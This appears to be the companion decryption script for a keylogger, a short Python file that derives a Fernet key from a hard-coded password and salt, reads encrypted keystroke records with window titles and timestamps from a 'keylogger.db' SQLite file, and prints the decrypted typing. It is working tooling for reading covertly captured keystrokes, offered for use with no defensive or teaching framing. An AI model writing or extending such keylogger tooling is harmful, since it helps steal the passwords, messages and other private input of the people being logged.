import sqlite3
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
import base64
import json

# Same encryption settings as your client
SALT = b'salt_123456789012'
PASSWORD = b'your-secure-password'

def get_encryption_key():
    kdf = PBKDF2HMAC(
        algorithm=hashes.SHA256(),
        length=32,
        salt=SALT,
        iterations=100000,
    )
    key = base64.urlsafe_b64encode(kdf.derive(PASSWORD))
    return key

def decrypt_data(encrypted_hex):
    try:
        key = get_encryption_key()
        f = Fernet(key)
        encrypted_bytes = bytes.fromhex(encrypted_hex)
        decrypted = f.decrypt(encrypted_bytes)
        return decrypted.decode()
    except Exception as e:
        return f"[DECRYPT ERROR: {e}]"

# Connect to database
conn = sqlite3.connect('keylogger.db')
cursor = conn.cursor()

# Get all keystrokes
cursor.execute('SELECT id, keystrokes, window_title, timestamp FROM keystrokes ORDER BY timestamp DESC LIMIT 50')
rows = cursor.fetchall()

print("="*60)
print("DECRYPTED KEYSTROKES")
print("="*60)

for row in rows:
    log_id, encrypted_data, window, timestamp = row
    decrypted = decrypt_data(encrypted_data)
    
    print(f"\n[{timestamp}] - {window}")
    print(f"Decrypted: {decrypted}")
    print("-"*40)

conn.close()